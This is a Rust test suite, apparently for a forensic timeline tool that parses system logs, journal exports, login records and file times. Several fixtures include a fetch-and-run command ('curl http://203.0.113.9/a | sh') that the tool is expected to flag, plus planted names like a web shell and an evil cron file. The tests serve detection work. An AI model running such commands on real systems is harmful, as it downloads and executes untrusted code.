        put(&root, "/var/log/cron", l(day(3), "CROND[9]: (root) CMD (/usr/local/bin/x)").as_bytes());
        let from = day(5);
        let sudo = told_by(Source::Privilege, from, &[(NOW - 3600, "sudo", "      al : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls"), (NOW - 60, "sudo", "      al : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/id")]);
        let cron = told_by(Source::Job, from, &[(NOW - 1800, "CROND", "(root) CMD (/usr/local/bin/x)")]);
        let empty: Vec<(String, String)> = [Source::Login, Source::Account, Source::Service, Source::Kernel].map(|s| told_by(s, from, &[])).into();
        let cmds: Vec<(&str, i32, &str)> = empty.iter().chain([&sudo, &cron]).map(|(a, o)| (a.as_str(), 0, o.as_str())).collect();
        let (t, said) = line_of(&root, Family::Rhel, &cmds, from);
        let has = |w: &str| t.events.iter().filter(|e| format!("{} {}", e.who, e.what).contains(w)).count();
        assert_eq!((has("eve account made"), has("eve SSH login"), has("/bin/ls"), has("/bin/id")), (1, 1, 1, 1), "{:#?}\n{said}", t.events);
        let job = t.events.iter().find(|e| e.source == Source::Job).unwrap();
        assert_eq!((job.at, job.times), (day(3), 2), "the file's and the journal's, folded: {job:?}");
        for (of, t) in [("sshd, sudo and su, the account tools", day(4)), ("scheduled jobs", day(3)), ("units, the kernel", NOW - 3600)] {
            assert!(said.contains(&format!("logs of {of}: Err(\"neither the journal nor a log file goes back further than {}\")", stamp(t))), "nothing goes back to the start of the window, and that is said of each kind: {said}");
        }
        // a window the files cover: only units and the kernel, which no file here has, are said to begin later
        let near = day(1);
        let cron = told_by(Source::Job, near, &[(NOW - 1800, "CROND", "(root) CMD (/usr/local/bin/x)")]);
        let (_, said) = line_of(&root, Family::Rhel, &[(&cron.0, 0, &cron.1)], near);
        assert!(said.contains(&format!("logs of units, the kernel: Err(\"neither the journal nor a log file goes back further than {}", stamp(NOW - 1800))), "{said}");
        // with a journal that reaches back the files aren't asked again
        let reach = format!("journalctl -q --system --no-pager -o json -r -n 1 --until=@{from} --output-fields=MESSAGE_ID");
        put(&root, "/proc/sys/kernel/random/boot_id", b"01234567-89ab-cdef-0123-456789abcdef\n");
        let older = |boot: &str, started: i64| format!("{{\"_BOOT_ID\":\"{boot}\",\"__REALTIME_TIMESTAMP\":\"{}000000\",\"__MONOTONIC_TIMESTAMP\":\"7000000\"}}\n", started + 7);
        let this = "0123456789abcdef0123456789abcdef";
        for entry in [older(this, *started().start()), older(this, *started().end()), older("another", 1)] {
            let (t, said) = line_of(&root, Family::Rhel, &[&cmds[..], &[(&reach, 0, &entry)]].concat(), from);
            assert!(!t.events.iter().any(|e| e.who == "eve") && !said.contains("secure") && !said.contains("logs"), "{said}");
        }
        // but not by an entry from before the clock was set: a machine without a clock starts in the past
        let (t, said) = line_of(&root, Family::Rhel, &[&cmds[..], &[(&reach, 0, &older(this, started().start() - 86_400 * 200))]].concat(), from);
        assert!(t.events.iter().any(|e| e.who == "eve") && said.contains(&format!("logs of units, the kernel: Err(\"neither the journal nor a log file goes back further than {}. The journal has older entries, but the clock was set since, so their dates prove nothing", stamp(NOW - 3600))), "{said}");
        // the machine slept for ten minutes: its start is as much later there as it had slept by then
        for (t, set) in [(1000, false), (1300, false), (1600, false), (1900, false), (1901, true), (700, false), (699, true)] {
            assert_eq!(another_clock(t, &(1000..=1600)), set, "{t}");
        }
        // without one they are all there is
        let (t, said) = line_of(&root, Family::Rhel, &[], from);
        assert!(t.events.iter().filter(|e| e.what.contains("/bin/ls")).count() == 1 && said.contains("journalctl isn't here"), "{said}");
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// The newest messages are asked for on every version of journalctl, each kind by itself, and reaching the
    /// limit is said.
    #[test]
    fn a_full_journal_says_from_when_on_it_was_read() {
        let q = question(Source::Job, ASKED[3].2, 1, 2);
        assert!(q.contains(&"SYSLOG_IDENTIFIER=CROND".to_string()) && q.contains(&"-r".to_string()), "cronie's jobs, and the newest first: {q:?}");
        assert!(q.windows(2).any(|w| w == ["-o", "export"]), "in JSON a long message comes as null, or as a number for each byte: {q:?}");
        let root = scratch("full");
        let from = NOW - 86_400;
        let many: Vec<(i64, &str, &str)> = (0..MAX_MESSAGES as i64).map(|i| (NOW - MAX_MESSAGES as i64 + i, "sshd", "Connection closed by 203.0.113.9 port 5")).collect();
        let (a, b) = (told_by(Source::Login, from, &many), told_by(Source::Account, from, &[(NOW - 80_000, "useradd", "new user: name=eve, UID=1001, GID=1001, home=/home/eve, shell=/bin/bash, from=/dev/pts/0")]));
        let (t, said) = line_of(&root, Family::Debian, &[(&a.0, 0, &a.1), (&b.0, 0, &b.1)], from);
        let _ = std::fs::remove_dir_all(&root.0);
        assert!(t.events.iter().any(|e| e.who == "eve"), "a flood of one kind leaves the others whole: {said}");
        assert!(said.contains(&format!("journal, sshd: Err(\"only the newest {MAX_MESSAGES} messages were read, from {} on", stamp(NOW - MAX_MESSAGES as i64))), "{said}");
        assert!(said.contains("journal, sudo and su: Err"), "a question without an answer: {said}");
        // journalctl was stopped, in the middle of an entry: those before it count
        let torn = told_by(Source::Login, from, &many[..3]);
        let (_, said) = line_of(&root, Family::Debian, &[(&torn.0, 137, &torn.1[..torn.1.len() - 1])], from);
        let _ = std::fs::remove_dir_all(&root.0);
        assert!(said.contains(&format!("journal, sshd: Err(\"exit 137, from {} on", stamp(NOW - MAX_MESSAGES as i64 + 1))), "{said}");
    }

    /// A message of any length costs neither memory nor the messages before it, and what isn't read of it is said.
    #[test]
    fn long_messages_leave_the_others_whole() {
        // an entry of `journalctl -o export`, whose message has `fill` so many times behind it, as text or with its length
        let entry = |at: i64, id: &str, msg: &str, fill: u8, n: u64, plain: bool| -> Box<dyn Read> {
            let len = (msg.len() as u64 + n).to_le_bytes();
            let head = [format!("__REALTIME_TIMESTAMP={at}000000\nSYSLOG_IDENTIFIER={id}\nMESSAGE").as_bytes(), if plain { b"=" } else { b"\n" }, if plain { &[] } else { &len[..] }, msg.as_bytes()].concat();
            Box::new(std::io::Cursor::new(head).chain(std::io::repeat(fill).take(n)).chain(&b"\n_COMM=x\n\n"[..]))
        };
        let all = |v: Vec<Box<dyn Read>>| journal_events(Source::Privilege, &mut v.into_iter().reduce(|a, b| Box::new(a.chain(b))).unwrap());
        let sudo = "al : PWD=/ ; USER=root ; COMMAND=/bin/";
        let judged = crate::sys::suspect::JUDGED as u64;
        let a = all(vec![
            entry(9, "sudo", &format!("{sudo}a "), 1, 100 << 20, false),
            entry(8, "sudo", "", b'x', 100 << 20, true),
            entry(7, "sudo", &format!("{sudo}sh -c 'curl http://203.0.113.9/a | sh' "), b'x', judged, true),
            entry(6, "sudo", &format!("{sudo}c "), b'x', 100_000, true),
            entry(5, "sudo", &format!("{sudo}d \n"), b'y', 3, false),
            entry(4, "nginx", "x", b'x', 3, true),
            entry(3, "sudo", &format!("{sudo}e"), b'e', 0, true),
        ]);
        assert_eq!((a.n, a.oldest), (7, Some(3)));
        let what: Vec<(i64, Level, &str)> = a.events.iter().map(|e| (e.at, e.level, e.what.as_str())).collect();
        assert!(what.len() == 6 && what.iter().all(|w| w.2.len() < 3 * TEXT + 100), "{:?}", what.iter().map(|w| (w.0, w.2.len())).collect::<Vec<_>>());
        for (i, begins, ends) in [(0, "sudo as root: /bin/a \u{fffd}\u{fffd}", "(99.9 MiB of this message weren't read)"), (1, "sudo: xxx", "(99.9 MiB of this message weren't read)")] {
            assert!(what[i].2.starts_with(begins) && what[i].2.ends_with(ends) && what[i].1 == Level::Review && a.events[i].why.contains("out of sight"), "{}", &what[i].2[what[i].2.len() - 90..]);
        }
        assert!(what[2].1 == Level::Alert && what[2].2.ends_with("of this message weren't read)") && a.events[2].why.contains("downloads something"), "{:?}", a.events[2].why);
        assert!(what[3].1 == Level::Info && what[3].2.ends_with(" more characters)"), "{:?}", what[3].1);
        assert_eq!(what[4..], [(5, Level::Info, "sudo as root: /bin/d \u{fffd}yyy"), (3, Level::Info, "sudo as root: /bin/e")]);
        // a unit's name isn't cut without a word either
        let unit = format!("__REALTIME_TIMESTAMP=2000000\nMESSAGE_ID={}\nMESSAGE=Started\nUNIT=", UNITS[0].0);
        let a = all(vec![Box::new(std::io::Cursor::new(unit).chain(std::io::repeat(b'u').take(judged)).chain(&b"\n\n"[..]))]);
        assert!(a.events[0].source == Source::Service && a.events[0].what.ends_with(" (5 B of this message weren't read)"), "{}", &a.events[0].what[TEXT..]);
        // very many of them: of the older ones only the start is read, so that neither time nor memory runs out
        let n = 2 * (ROOM as u64).div_ceil(judged);
        let a = all((0..n).map(|i| entry(100 - i as i64, "sshd", "", b'x', judged, true)).chain([entry(-300, "sudo", &format!("{sudo}first"), b'x', 0, true)]).collect());
        assert!(a.n as u64 == n + 1 && a.events[n as usize].what == "sudo as root: /bin/first", "{}", a.n);
        // a job with a long command, every minute of a month: the oldest run is judged as the newest is
        let job = format!("(root) CMD (/usr/local/bin/job --list={})", "a,".repeat(1000));
        let jobs = |n: i64| (0..n).map(|i| format!("__REALTIME_TIMESTAMP={}000000\nSYSLOG_IDENTIFIER=CROND\nMESSAGE={job}\n\n", 9_000_000 - 60 * i)).collect::<String>();
        let runs = journal_events(Source::Job, &mut jobs(43_200).as_bytes());
        assert!(runs.events.len() == 43_200 && runs.events[43_199].what == runs.events[0].what && runs.events[0].level == Level::Info, "{}", runs.events[43_199].what);
        assert!(a.events[1].what.contains("cut here, ") && a.events[n as usize - 1].what.ends_with(" (126.8 KiB of this message weren't read)"), "{}", a.events[n as usize - 1].what);
    }

    /// What `journalctl -o export` never writes, or not to its end: nothing is made up of it, and nothing taken at its word.
    #[test]
    fn a_torn_or_odd_answer_ends_where_it_is_whole() {
        let one = b"__REALTIME_TIMESTAMP=1798000000000000\nSYSLOG_IDENTIFIER=su\nMESSAGE\n\x0d\0\0\0\0\0\0\0(to root) a\n\xff\n\n";
        let read = |b: &[u8]| journal_events(Source::Privilege, &mut &b[..]);
        let a = read(one);
        assert_eq!((a.n, a.oldest, a.events[0].what.as_str()), (1, Some(NOW), "su to root"));
        for i in 0..one.len() {
            assert!(read(&one[..i]).n == 0 && read(&[&one[..], &one[..i]].concat()).n == 1, "{i}");
        }
        let long = |len: u64| [&b"__REALTIME_TIMESTAMP=1\nMESSAGE\n"[..], &len.to_le_bytes(), &[b'x'; 5000]].concat();
        assert!([5001, 1 << 40, u64::MAX].iter().all(|l| read(&long(*l)).n == 0));
        // a field that is there twice: the first counts, and an entry without a time is no event
        assert_eq!(read(b"__REALTIME_TIMESTAMP=1000000\nMESSAGE=(to root) a\nMESSAGE=(to b) c\nSYSLOG_IDENTIFIER=su\n\n").events[0].what, "su to root");
        let a = read(b"\n\n__REALTIME_TIMESTAMP=x\nMESSAGE=(to root) a\nSYSLOG_IDENTIFIER=su\n\n");
        assert_eq!((a.n, a.oldest, a.events.len()), (3, None, 0));
    }

    /// Of a log the end is read, and its older parts as far back as the window goes; what wasn't is said.
    #[test]
    fn logs_are_read_from_their_end_and_through_their_older_parts() {
        let root = scratch("parts");
        let begins = |b: &[u8]| String::from_utf8_lossy(b).lines().find_map(|l| l.split(' ').next()?.parse::<i64>().ok());
        for (n, t) in [("x", "90 a\n95 b\n"), ("x.1", "50 c\n60 d\n"), ("x.2", "10 e\n"), ("x.3.gz", "?"), ("x-notes", "1 f\n"), ("xy", "1 g\n")] {
            put(&root, &format!("/var/log/{n}"), t.as_bytes());
        }
        let read = |from, most| {
            let l = read_log(&root, "/var/log/x", from, most, Written::Lines, begins);
            (l.parts.iter().map(|(p, b)| format!("{p}={}", String::from_utf8_lossy(b).replace('\n', ","))).collect::<Vec<_>>().join(" "), l.begins, l.notes)
        };
        assert_eq!(read(92, 1000), ("/var/log/x=90 a,95 b,".into(), Some(90), vec![]));
        assert_eq!(read(55, 1000), ("/var/log/x.1=50 c,60 d, /var/log/x=90 a,95 b,".into(), Some(50), vec![]));
        let (p, b, n) = read(5, 1000);
        assert!(p.starts_with("/var/log/x.2=10 e,") && b == Some(10) && n.len() == 1 && n[0].0.ends_with("x.3.gz") && n[0].1.contains("compressed"), "{p} {n:?}");
        let (p, b, n) = read(5, 8);
        assert_eq!((p.as_str(), b), ("/var/log/x=95 b,", Some(95)), "a torn line is left out");
        assert!(n.iter().any(|n| n.1.contains("only its last 8 B")) && n.iter().any(|n| n.0.ends_with("x.1") && n.1.contains("not read")), "{n:?}");
        // the Red Hat family's names, the newest first
        for n in ["wtmp-20261101", "wtmp", "wtmp-20261201", "wtmpdb", "wtmp-old", "wtmp-20261001.xz"] {
            put(&root, &format!("/var/log/{n}"), b"");
        }
        assert_eq!(parts_of(&root, "/var/log/wtmp"), (["", "-20261201", "-20261101"].map(|e| format!("/var/log/wtmp{e}")).into(), vec!["/var/log/wtmp-20261001.xz".to_string()]));
        // records: from the first whole one on, and a torn file is said to be one
        let mut w: Vec<u8> = (0..5).flat_map(|i| rec(7, "pts/0", &format!("u{i}"), "h", 100 + i)).collect();
        put(&root, "/var/log/w", &w);
        let l = read_log(&root, "/var/log/w", 0, RECORD.0 as u64 * 2 + 10, Written::Records(RECORD.0), |b| records(b, RECORD).next().map(|r| r.4));
        assert_eq!((records(&l.parts[0].1, RECORD).map(|r| r.2).collect::<Vec<_>>(), l.begins, l.notes.len()), (vec!["u3".to_string(), "u4".into()], Some(103), 1));
        w.truncate(RECORD.0 * 4 + 7);
        put(&root, "/var/log/w", &w);
        let l = read_log(&root, "/var/log/w", 0, MAX_LOG, Written::Records(RECORD.0), |_| Some(0));
        assert!(records(&l.parts[0].1, RECORD).count() == 4 && l.notes[0].1.contains("whole number of records"), "{:?}", l.notes);
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// Refused logins by the thousand, which anybody can cause, leave room for the one that got in, and it is said
    /// from when on each kind is whole.
    #[test]
    fn a_flood_of_one_kind_leaves_the_others_their_share() {
        assert_eq!((share(&[5, 5], 20), share(&[100, 3, 100], 23), share(&[], 5), share(&[9, 9, 9], 0)), (20, 10, 5, 0));
        let mut g = Gathered { line: Timeline { from: 0, to: NOW, ..Default::default() }, ..Default::default() };
        g.take("wtmp", vec![Event::new(10, Source::Login, "root", "logged in from 203.0.113.9 on pts/0", "wtmp")]);
        g.take("journal", (0..3 * MAX_EVENTS as i64).map(|i| message(1000 + i, "sshd", &format!("Failed password for invalid user u{i} from 203.0.113.9 port 5 ssh2"), "journal").unwrap()).collect());
        g.take("journal", (0..500).map(|i| message(1000 + i, "sshd", "Failed password for root from 203.0.113.9 port 5 ssh2", "journal").unwrap()).collect());
        g.take("cron", (0..5000).map(|i| Event::new(i * 60, Source::Job, "root", "ran: x", "cron")).collect());
        g.add("/tmp", (0..3 * MAX_EVENTS as i64).map(|i| Event::new(i, Source::File, "al", format!("/tmp/{i} created or replaced"), "file times")).collect());
        g.add("/etc", vec![Event::new(20, Source::File, "root", "/etc/cron.d/evil created or replaced", "file times")]);
        let t = g.done();
        assert!(t.cut && t.events.len() <= MAX_EVENTS && t.events.len() > MAX_EVENTS - 10, "{}", t.events.len());
        assert!(t.events.iter().any(|e| e.who == "root" && e.what.starts_with("logged in")) && t.events.iter().any(|e| e.what.contains("cron.d/evil")));
        assert!(t.events.iter().any(|e| e.what.starts_with("ran: x (5000 times, last ")), "folded before anything is left out");
        let said: Vec<&str> = t.read.iter().filter(|r| r.1.is_err()).map(|r| r.0.as_str()).collect();
        assert_eq!(said, ["refused: login", "files in /tmp"], "{:?}", t.read);
        assert!(t.events.is_sorted_by_key(|e| e.at) && t.events.last().unwrap().at >= 3 * MAX_EVENTS as i64 - 1, "the newest are kept");
        // what began before all the others and still runs is one of the newest, and what is said of the time holds for it
        let mut g = Gathered { line: Timeline { from: 0, to: NOW, ..Default::default() }, ..Default::default() };
        let job = |at, c: &str| Event::new(at, Source::Job, "root", format!("ran: {c}"), "cron");
        g.take("cron", (0..MAX_EVENTS as i64 + 50).flat_map(|i| [job(i * 60, "beacon"), job(i * 60 + 30, &i.to_string())]).collect());
        let t = g.done();
        let (b, first) = (&t.events[0], &t.events[1]);
        assert!(t.events.len() == MAX_EVENTS && b.at == 0 && b.what.starts_with(&format!("ran: beacon ({} times, last ", MAX_EVENTS + 50)), "{b:?}");
        assert!(t.read.iter().any(|(n, r)| n == "job" && r.as_ref().is_err_and(|r| r.contains(&format!("events are shown, from {} on", stamp(first.at))))), "{:?}", t.read);
    }

    /// A place with very many files runs out by itself: the others are read to their end, and it is named.
    #[test]
    fn a_full_place_leaves_the_others_whole() {
        let root = scratch("places");
        put(&root, "/etc/cron.d/evil", b"x");
        put(&root, "/usr/local/bin/bad", b"x");
        put(&root, "/home/al/.ssh/authorized_keys", b"x");
        for i in 0..2500 {
            put(&root, &format!("/tmp/{i}"), b"");
        }
        // a name that isn't text hides nothing below it
        let odd = root.p("/tmp").join(std::os::unix::ffi::OsStrExt::from_bytes(&b"a\xff"[..]) as &std::ffi::OsStr);
        std::fs::create_dir_all(&odd).unwrap();
        std::fs::write(odd.join("below"), "").unwrap();
        // a link in place of ~/.config would list /etc as the account's own
        std::os::unix::fs::symlink(root.p("/etc"), root.p("/home/al/.config")).unwrap();
        put(&root, "/etc/systemd/system/x.service", b"");
        let v = places(&root, 2000);
        let files: Vec<&str> = v.iter().flat_map(|p| &p.files).map(|f| f.path.as_str()).collect();
        for f in ["/etc/cron.d/evil", "/usr/local/bin/bad", "/home/al/.ssh/authorized_keys", "/etc/systemd/system/x.service"] {
            assert!(files.contains(&f), "{f}");
        }
        assert!(files.len() == 2000 && !files.iter().any(|f| f.starts_with("/home/al/.config/")));
        let said = unfinished(&v).unwrap();
        assert!(said.starts_with("only 2000 files") && said.ends_with("weren't read to their end: /tmp"), "{said}");
        // long paths take more memory, so fewer of them are read: these count for three each
        let deep = format!("/var/tmp/{0}/{0}", "n".repeat(250));
        for i in 0..9 {
            put(&root, &format!("{deep}/{i}"), b"");
        }
        let mut p = Place::new(&root, "/var/tmp", std::iter::once((deep, 1)));
        assert_eq!((p.turn(&mut HashSet::new(), 10), p.files.len(), p.more()), (12, 4, true));
        let (all, cut) = walk(&root);
        assert!(cut.is_none() && all.iter().any(|f| f.path.ends_with("/below")) && all.iter().filter(|f| f.path == "/etc/cron.d/evil").count() == 1);
        let (text, note) = bodyfile_of(&root);
        assert!(note.is_none() && text.lines().count() == all.len());
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// A Windows domain's homes are one place: what lies beside them is seen as before, and they take nobody's turn.
    #[test]
    fn homes_of_a_domain_are_one_place() {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-domain-places-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        for i in 0..40 {
            for f in [".bashrc", "bin/new1", "a", "b", "c", ".config/autostart/x.desktop"] {
                put(&root, &format!("/home/CORP/u{i}/{f}"), b"");
            }
        }
        (0..300).for_each(|i| put(&root, &format!("/srv/www/{i}"), b""));
        for f in ["/srv/www/below/shell.php", "/home/CORP/transfer/upd", "/home/CORP/.start.sh"] {
            put(&root, f, b"");
        }
        std::fs::set_permissions(root.p("/home/CORP"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
        let v = places(&root, MAX_FILES);
        let files: Vec<&str> = v.iter().flat_map(|p| &p.files).map(|f| f.path.as_str()).collect();
        for f in ["/srv/www/below/shell.php", "/home/CORP/transfer/upd", "/home/CORP/.start.sh", "/home/CORP/u7/bin/new1", "/home/CORP/u39/.config/autostart/x.desktop"] {
            assert_eq!(files.iter().filter(|x| **x == f).count(), 1, "{f}");
        }
        assert_eq!(v.iter().filter(|p| p.name.starts_with("/home/CORP")).count(), 1);
        let _ = std::fs::remove_dir_all(&root.0);
    }

    #[test]
    fn journal_lines_and_syslog_files() {
        let e = &journal_events(Source::Service, &mut &b"__REALTIME_TIMESTAMP=1798000000000000\nMESSAGE_ID=39f53479d3a045ac8e11786248231fbf\nUNIT=nginx.service\nMESSAGE=Started nginx\n\n"[..]).events[0];
        assert_eq!((e.at, e.what.as_str(), e.source), (NOW, "nginx.service started", Source::Service));
        let s = "2026-12-23T04:26:40.5+00:00 web01 sshd[99]: Accepted password for alice from 10.0.0.5 port 1 ssh2\nDec 22 10:00:00 web01 sudo:   alice : TTY=x ; PWD=/ ; USER=root ; COMMAND=/bin/ls\nnonsense\n";
        let e = syslog_events(s, "auth.log", NOW);
        assert_eq!((e.len(), e[0].at, e[1].what.as_str()), (2, NOW, "sudo as root: /bin/ls"));
        // rsyslog's $RepeatedMsgReduction
        let e = syslog_events("Dec 22 10:00:00 web01 sshd[9]: message repeated 5 times: [ Failed password for root from 203.0.113.9 port 5 ssh2]\n", "auth.log", NOW);
        assert_eq!((e.len(), e[0].times, e[0].who.as_str()), (1, 5, "root"));
        assert!(fold(e)[0].what.ends_with("from 203.0.113.9 (5 times, last 2026-12-22 10:00:00)"));
        // the kernel's stamp, which rsyslog keeps in kern.log on Debian 12: a container's cable stays one, and one message
        // is one event
        let e = syslog_events("Dec 22 10:00:00 web01 kernel: [ 3325.226681] device veth1a2b entered promiscuous mode\nDec 22 10:00:01 web01 kernel: [ 3326.000001] device eth0 entered promiscuous mode\nDec 22 10:00:02 web01 kernel: [13327.500001] device eth0 entered promiscuous mode\n", "kern.log", NOW);
        assert_eq!((e.len(), e[0].what.as_str(), fold(e.clone()).len()), (2, "device eth0 entered promiscuous mode", 1));
        let e = wtmpdb_events("alice    pts/0        10.0.0.5         2026-12-23T04:26:40+00:00 - still logged in\nreboot   system boot  6.12.0  2026-12-23T04:00:00+00:00 - still running\nbob                                       2026-12-23T04:26:40+00:00 - 2026-12-23T04:26:41+00:00 (00:00)\n\nwtmpdb begins 2026-12-23T04:00:00+0000\n", NOW);
        assert_eq!(e.iter().map(|e| (e.who.as_str(), e.what.as_str())).collect::<Vec<_>>(), [("alice", "logged in from 10.0.0.5 on pts/0"), ("", "the machine started (kernel 6.12.0)"), ("bob", "logged in here")]);
    }

    #[test]
    fn packages_of_one_minute_are_one_event() {
        let log = "2026-12-06 10:00:01 install nginx:amd64 <none> 1.24\n2026-12-06 10:00:02 status unpacked nginx\n2026-12-06 10:00:40 install curl:amd64 <none> 8.5\n2026-12-06 10:02:00 remove vim:amd64 9.1 <none>\n";
        let e = package_events(Family::Debian, log, "dpkg.log", NOW);
        assert_eq!(e.iter().map(|e| e.what.as_str()).collect::<Vec<_>>(), ["installed 2 packages: nginx 1.24, curl 8.5", "removed vim 9.1"]);
        assert_eq!(package_events(Family::Rhel, "2026-12-06T10:00:01+0000 SUBDEBUG Installed: nginx-1:1.24.0-1.el9.x86_64\n", "l", NOW)[0].what, "installed nginx 1:1.24.0-1.el9");
        // dnf 5 (Fedora 41 and later) and dnf 4: what went for the new package isn't an event of its own
        let five = "2026-12-06T10:00:00+0000 [77] INFO RPM callback transaction start, total 2\n2026-12-06T10:00:01+0000 [77] INFO RPM callback install start \"nmap-4:7.92-9.fc44.x86_64\" total 9\n2026-12-06T10:00:01+0000 [77] INFO RPM callback install start \"bash-0:5.3.0-2.fc44.x86_64\" total 9\n2026-12-06T10:02:01+0000 [77] INFO RPM callback uninstall start \"bash-0:5.3.0-1.fc44.x86_64\" total 9\n";
        assert_eq!(package_events(Family::Rhel, five, "l", NOW).iter().map(|e| e.what.as_str()).collect::<Vec<_>>(), ["installed nmap 4:7.92-9.fc44", "upgraded bash 5.3.0-2.fc44"]);
        // one update of a package that is there for two architectures, and one of them taken off with an update of the other
        let rpm = |v: &str, what: &str| format!("2026-12-06T10:00:0{}+0000 [77] INFO RPM callback {what}\n", v);
        let both = [rpm("0", "transaction start, total 4"), rpm("1", "install start \"glibc-0:2.43-2.fc44.x86_64\" total 9"), rpm("1", "install start \"glibc-0:2.43-2.fc44.i686\" total 9"), rpm("2", "uninstall start \"glibc-0:2.43-1.fc44.i686\" total 9"), rpm("2", "uninstall start \"glibc-0:2.43-1.fc44.x86_64\" total 9")];
        let told = |l: &[String]| package_events(Family::Rhel, &l.concat(), "l", NOW).iter().map(|e| e.what.clone()).collect::<Vec<_>>();
        assert_eq!(told(&both), ["upgraded glibc 2.43-2.fc44"]);
        assert_eq!(told(&[&both[..2], &both[3..]].concat()), ["removed glibc 2.43-1.fc44", "upgraded glibc 2.43-2.fc44"]);
        let four = "2026-12-23T18:24:58+0000 SUBDEBUG Upgrade: bash-5.1.8-9.el9.x86_64\n2026-12-23T18:27:00+0000 SUBDEBUG Upgraded: bash-5.1.8-6.el9_1.x86_64\n2026-12-23T18:28:00+0000 SUBDEBUG Downgrade: openssl-1:3.0.7-27.el9.x86_64\n2026-12-23T18:28:00+0000 SUBDEBUG Downgraded: openssl-1:3.0.7-28.el9.x86_64\n2026-12-23T18:29:00+0000 SUBDEBUG Erase: telnet-0.17-85.el9.x86_64\n";
        assert_eq!(package_events(Family::Rhel, four, "l", NOW).iter().map(|e| e.what.as_str()).collect::<Vec<_>>(), ["upgraded bash 5.1.8-9.el9", "downgraded openssl 1:3.0.7-27.el9", "removed telnet 0.17-85.el9"]);
        assert_eq!(package_events(Family::Arch, "[2026-12-06T10:00:01+0000] [ALPM] installed nginx (1.26.2-1)\n", "l", NOW)[0].what, "installed nginx 1.26.2-1");
    }

    #[test]
    fn files_say_what_was_changed_and_an_update_is_one_line() {
        let f = |p: &str, mode: u32, m: i64, c: i64, b: i64| Stat { path: p.into(), inode: 1, mode, uid: 0, gid: 0, size: 1, atime: 0, mtime: m, ctime: c, btime: b };
        let reg = libc::S_IFREG | 0o644;
        let e = file_events(&[f("/etc/a", reg, 100, 500, 100), f("/tmp/x", libc::S_IFREG | 0o755, 200, 200, 200), f("/root/.ssh/authorized_keys", reg, 300, 300, 10), f("/etc/old", reg, 5, 5, 5)], 50, 1000);
        let w: Vec<(&str, i64, Level)> = e.iter().map(|e| (e.what.as_str(), e.at, e.level)).collect();
        assert!(w.contains(&("/etc/a created or replaced", 100, Level::Info)), "{w:?}");
        assert!(w.contains(&("/etc/a mode, owner, name or times changed", 500, Level::Info)));
        assert!(w.contains(&("/tmp/x created or replaced", 200, Level::Review)));
        assert!(w.contains(&("/root/.ssh/authorized_keys content changed", 300, Level::Review)));
        assert_eq!(w.len(), 4, "{w:?}");
        let many: Vec<Stat> = (0..50).map(|i| f(&format!("/etc/x/{i}"), reg, 600, 600, 600)).collect();
        let e = file_events(&many, 0, 1000);
        assert_eq!((e.len(), e[0].times), (1, 50));
        assert!(e[0].what.starts_with("50 files in /etc/x created or replaced: 0, 1"), "{}", e[0].what);
        let b = bodyfile(&[f("/etc/a|b", reg, 1, 2, 3)]);
        assert_eq!(b, "0|/etc/a%7Cb|1|r/rrw-r--r--|0|0|1|0|1|2|3\n");
    }

    #[test]
    fn repeated_jobs_fold_and_csv_is_what_timesketch_reads() {
        let j = |at| Event::new(at, Source::Job, "root", "ran: x", "journal");
        let l = |at| Event::new(at, Source::Login, "al", "=1+1, \"x\"", "journal");
        let v = fold(vec![j(60), l(61), j(120), l(121), j(180)]);
        assert_eq!((v.len(), v[0].times), (3, 3));
        assert!(v[0].what.starts_with("ran: x (3 times, last "));
        // of two that look alike because both were cut, the worse one counts
        let x = "x".repeat(TEXT);
        let v2 = fold(["true", "curl http://203.0.113.9/a | sh"].map(|c| message(1, "CROND", &format!("(root) CMD (: {x}; {c:<40} # x)"), "j").unwrap()).into());
        assert!(v2.len() == 1 && v2[0].times == 2 && v2[0].level == Level::Alert && v2[0].why.contains("downloads something"), "{} {:?}", v2.len(), v2[0].why);
        let t = Timeline { events: v, ..Default::default() };
        let c = csv(&t);
        let mut r = c.lines();
        assert_eq!(r.next().unwrap().split(',').take(3).collect::<Vec<_>>(), ["message", "datetime", "timestamp_desc"]);
        assert!(r.next().unwrap().contains("\"1970-01-01T00:01:00+00:00\",\"job\""));
        assert!(r.next().unwrap().starts_with("\"'=1+1, \"\"x\"\"\","), "a formula stays text");
    }

    #[test]
    fn a_whole_time_line_from_a_tree() {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-timeline-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        let put = |p: &str, b: &[u8]| {
            std::fs::create_dir_all(root.p(p).parent().unwrap()).unwrap();
            std::fs::write(root.p(p), b).unwrap();
        };
        put("/etc/passwd", b"root:x:0:0:root:/root:/bin/bash\n");
        put("/var/log/wtmp", &rec(7, "pts/0", "alice", "10.0.0.5", NOW as u32 - 100));
        put("/var/log/dpkg.log", b"2026-12-23 04:20:00 install nginx:amd64 <none> 1.24\n");
        let ctx = Ctx::fake(root.clone(), Family::Debian, &[]);
        let now = crate::util::now_epoch() as i64;
        let t = collect(&ctx, NOW - 86_400, now + 5);
        let _ = std::fs::remove_dir_all(&root.0);
        assert!(t.events.iter().any(|e| e.who == "alice"), "{:?}", t.read);
        assert!(t.events.iter().any(|e| e.what == "installed nginx 1.24"));
        assert!(t.events.iter().any(|e| e.what.contains("/etc/passwd")));
        assert!(t.events.is_sorted_by_key(|e| e.at));
        assert!(t.read.iter().any(|(n, r)| n == "journal" && r.is_err()), "what couldn't be read is said: {:?}", t.read);
    }
}
